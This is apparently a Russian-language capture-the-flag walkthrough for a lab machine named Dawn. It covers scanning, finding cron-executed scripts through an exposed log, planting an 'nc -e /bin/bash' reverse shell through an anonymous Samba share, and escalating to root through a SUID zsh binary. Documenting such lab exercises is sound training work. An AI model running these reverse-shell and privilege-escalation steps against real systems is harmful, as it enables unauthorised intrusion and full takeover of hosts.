Цель -получить права доступа пользователя root(сложность: Easy)

Решение:

1.Узнаём IP-адрес жертвы:
```bash
  sudo netdiscover -r 10.0.2.0/24
```
10.0.2.12

2.Сканируем порты жертвы:
```bash
  nmap -sS -sC -sV -p- -v 10.0.2.12 -oN dawn_nmap
```
```bash
  Starting Nmap 7.99 ( https://nmap.org ) at 2026-07-28 09:34 -0400
  NSE: Loaded 158 scripts for scanning.
  NSE: Script Pre-scanning.
  Initiating NSE at 09:34
  Completed NSE at 09:34, 0.00s elapsed
  Initiating NSE at 09:34
  Completed NSE at 09:34, 0.00s elapsed
  Initiating NSE at 09:34
  Completed NSE at 09:34, 0.00s elapsed
  Initiating ARP Ping Scan at 09:34
  Scanning 10.0.2.12 [1 port]
  Completed ARP Ping Scan at 09:34, 0.05s elapsed (1 total hosts)
  Initiating Parallel DNS resolution of 1 host. at 09:34
  Completed Parallel DNS resolution of 1 host. at 09:34, 0.50s elapsed
  Initiating SYN Stealth Scan at 09:34
  Scanning 10.0.2.12 [65535 ports]
  Discovered open port 3306/tcp on 10.0.2.12
  Discovered open port 445/tcp on 10.0.2.12
  Discovered open port 80/tcp on 10.0.2.12
  Discovered open port 139/tcp on 10.0.2.12
  Completed SYN Stealth Scan at 09:34, 2.76s elapsed (65535 total ports)
  Initiating Service scan at 09:34
  Scanning 4 services on 10.0.2.12
  Stats: 0:00:14 elapsed; 0 hosts completed (1 up), 1 undergoing Service Scan
  Service scan Timing: About 75.00% done; ETC: 09:35 (0:00:04 remaining)
  Completed Service scan at 09:35, 11.12s elapsed (4 services on 1 host)
  NSE: Script scanning 10.0.2.12.
  Initiating NSE at 09:35
  Completed NSE at 09:35, 0.40s elapsed
  Initiating NSE at 09:35
  Completed NSE at 09:35, 0.04s elapsed
  Initiating NSE at 09:35
  Completed NSE at 09:35, 0.00s elapsed
  Nmap scan report for 10.0.2.12
  Host is up (0.00019s latency).
  Not shown: 65531 closed tcp ports (reset)
  PORT     STATE SERVICE     VERSION
  80/tcp   open  http        Apache httpd 2.4.38 ((Debian))
  | http-methods: 
  |_  Supported Methods: GET POST OPTIONS HEAD
  |_http-title: Site doesn't have a title (text/html).
  |_http-server-header: Apache/2.4.38 (Debian)
  139/tcp  open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
  445/tcp  open  netbios-ssn Samba smbd 4.9.5-Debian (workgroup: WORKGROUP)
  3306/tcp open  mysql       MariaDB 5.5.5-10.3.15
  | mysql-info: 
  |   Protocol: 10
  |   Version: 5.5.5-10.3.15-MariaDB-1
  |   Thread ID: 13
  |   Capabilities flags: 63486
  |   Some Capabilities: ODBCClient, Support41Auth, SupportsLoadDataLocal, InteractiveClient, SupportsTransactions, IgnoreSigpipes, ConnectWithDatabase, Speaks41ProtocolNew, Speaks41ProtocolOld, LongColumnFlag, IgnoreSpaceBeforeParenthesis, SupportsCompression, DontAllowDatabaseTableColumn, FoundRows, SupportsAuthPlugins, SupportsMultipleStatments, SupportsMultipleResults
  |   Status: Autocommit
  |   Salt: B<D"y`S^_Co'p#XsZJCO
  |_  Auth Plugin Name: mysql_native_password
  MAC Address: 08:00:27:8F:1E:89 (Oracle VirtualBox virtual NIC)
  Service Info: Host: DAWN
  
  Host script results:
  | smb2-time: 
  |   date: 2026-07-28T13:35:03
  |_  start_date: N/A
  | smb-os-discovery: 
  |   OS: Windows 6.1 (Samba 4.9.5-Debian)
  |   Computer name: dawn
  |   NetBIOS computer name: DAWN\x00
  |   Domain name: dawn
  |   FQDN: dawn.dawn
  |_  System time: 2026-07-28T09:35:03-04:00
  | smb2-security-mode: 
  |   3.1.1: 
  |_    Message signing enabled but not required
  | smb-security-mode: 
  |   account_used: guest
  |   authentication_level: user
  |   challenge_response: supported
  |_  message_signing: disabled (dangerous, but default)
  | nbstat: NetBIOS name: DAWN, NetBIOS user: <unknown>, NetBIOS MAC: <unknown> (unknown)
  | Names:
  |   DAWN<00>             Flags: <unique><active>
  |   DAWN<03>             Flags: <unique><active>
  |   DAWN<20>             Flags: <unique><active>
  |   \x01\x02__MSBROWSE__\x02<01>  Flags: <group><active>
  |   WORKGROUP<00>        Flags: <group><active>
  |   WORKGROUP<1d>        Flags: <unique><active>
  |_  WORKGROUP<1e>        Flags: <group><active>
  |_clock-skew: mean: 1h19m59s, deviation: 2h18m33s, median: 0s
  
  NSE: Script Post-scanning.
  Initiating NSE at 09:35
  Completed NSE at 09:35, 0.00s elapsed
  Initiating NSE at 09:35
  Completed NSE at 09:35, 0.00s elapsed
  Initiating NSE at 09:35
  Completed NSE at 09:35, 0.00s elapsed
  Read data files from: /usr/share/nmap
  Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
  Nmap done: 1 IP address (1 host up) scanned in 15.19 seconds
             Raw packets sent: 65536 (2.884MB) | Rcvd: 65536 (2.621MB)
```

3.Проведём брутфорс директорий по 80му порту:
```bash
  feroxbuster -u http://10.0.2.12/
```
```bash
   ___  ___  __   __     __      __         __   ___
|__  |__  |__) |__) | /  `    /  \ \_/ | |  \ |__
|    |___ |  \ |  \ | \__,    \__/ / \ | |__/ |___
by Ben "epi" Risher 🤓                 ver: 2.13.1
───────────────────────────┬──────────────────────
 🎯  Target Url            │ http://10.0.2.12/
 🚩  In-Scope Url          │ 10.0.2.12
 🚀  Threads               │ 50
 📖  Wordlist              │ /usr/share/feroxbuster/raft-medium-directories.txt
 👌  Status Codes          │ All Status Codes!
 💥  Timeout (secs)        │ 7
 🦡  User-Agent            │ feroxbuster/2.13.1
 💉  Config File           │ /etc/feroxbuster/ferox-config.toml
 🔎  Extract Links         │ true
 🏁  HTTP methods          │ [GET]
 🔃  Recursion Depth       │ 4
───────────────────────────┴──────────────────────
 🏁  Press [ENTER] to use the Scan Management Menu™
──────────────────────────────────────────────────
403      GET       11l       32w        -c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
404      GET        9l       32w        -c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
301      GET        9l       28w      305c http://10.0.2.12/logs => http://10.0.2.12/logs/
200      GET       22l       84w      791c http://10.0.2.12/
200      GET        2l       37w      282c http://10.0.2.12/logs/management.log
404      GET        9l       34w      288c http://10.0.2.12/neuf%20giga%20photo
404      GET        9l       33w      283c http://10.0.2.12/Contact%20Us
301      GET        9l       28w      305c http://10.0.2.12/cctv => http://10.0.2.12/cctv/
404      GET        9l       33w      284c http://10.0.2.12/Donate%20Cash
404      GET        9l       33w      281c http://10.0.2.12/Site%20Map
404      GET        9l       33w      281c http://10.0.2.12/About%20Us
404      GET        9l       33w      284c http://10.0.2.12/Site%20Assets
403      GET       11l       33w      302c http://10.0.2.12/cctv/Style%20Library
403      GET       11l       33w      299c http://10.0.2.12/cctv/modern%20mom
403      GET       11l       33w      303c http://10.0.2.12/cctv/Planned%20Giving
403      GET       11l       33w      303c http://10.0.2.12/cctv/Privacy%20Policy
403      GET       11l       33w      299c http://10.0.2.12/cctv/New%20Folder
[####################] - 16s    60007/60007   0s      found:15      errors:0      
[####################] - 14s    30000/30000   2150/s  http://10.0.2.12/ 
[####################] - 2s     30000/30000   18248/s http://10.0.2.12/logs/ => Directory listing (add --scan-dir-listings to scan)
[####################] - 11s    30000/30000   2738/s  http://10.0.2.12/cctv/                                                                                                                                                                                                                                                                                              
```

4.Зайдя в директорию /logs мы видим разные логи этой системы при том, что прочитать мы можем только management.log. Там мы видим логи процессов, которые происходят в системе. Самые важные, которые нам понадобятся:
```bash
  /bin/sh -c /home/dawn/ITDEPT/product-control
  /bin/sh -c /home/dawn/ITDEPT/web-control
```

5.Создадим эти файлы на нашей атакующей машине со специальным скриптом, который позволяет подключаться к слушаемому порту:
```bash
  nc -e /bin/bash 10.0.2.15 9001&
```

6.Подключаемся, через найденный протокол Samba, к этой машине:
```bash
  smbclient //10.0.2.12/ITDEPT -N
```

7.Скачиваем в систему наши созданные файлы:
```bash
  Try "help" to get a list of possible commands.
  smb: \> ls
    .                                   D        0  Tue Jul 28 10:33:56 2026
    ..                                  D        0  Fri Aug  2 23:21:39 2019
    web-control                         A       32  Tue Jul 28 10:33:56 2026
    product-control                     A       32  Tue Jul 28 10:33:50 2026
  
                  7158264 blocks of size 1024. 2354596 blocks available
```

8.На атакующей машине начинаем прослушивать наш прописанный порт:
```bash
  nc -lvnp 9001
```
```bash
  listening on [any] 9001 ...
  connect to [10.0.2.15] from (UNKNOWN) [10.0.2.12] 58768
  ls
  html
  cd /
  ls
  bin
  boot
  dev
  etc
  home
  initrd.img
  initrd.img.old
  lib
  lib32
  lib64
  libx32
  lost+found
  media
  mnt
  opt
  proc
  root
  run
  sbin
  srv
  sys
  tmp
  usr
  var
  vmlinuz
  vmlinuz.old
```

9.Найдём файлы с SUID-битом:
```bash
  find / -perm -4000 -type f 2>/dev/null
```
найдено:
```bash
  /usr/sbin/mount.cifs
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/lib/policykit-1/polkit-agent-helper-1
/usr/lib/eject/dmcrypt-get-device
/usr/lib/openssh/ssh-keysign
/usr/bin/su
/usr/bin/newgrp
/usr/bin/pkexec
/usr/bin/passwd
/usr/bin/sudo
/usr/bin/mount
/usr/bin/zsh
/usr/bin/gpasswd
/usr/bin/chsh
/usr/bin/umount
/usr/bin/chfn
```

10.```bash /usr/bin/zsh``` это возможный путь к root! Попробуем его использовать:
```bash
  zsh
  id
  uid=33(www-data) gid=33(www-data) euid=0(root) groups=33(www-data)
```

11.Мы уже root, но по effective UID (euid=0). Получим полноценный root shell:
```bash
  python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'
```

```bash
  id  
  uid=0(root) gid=33(www-data) groups=33(www-data)
  sudo whoami
  root
  sudo -l
  Matching Defaults entries for root on dawn:
      env_reset, mail_badpass,
      secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin
  
  User root may run the following commands on dawn:
      (ALL : ALL) ALL
```
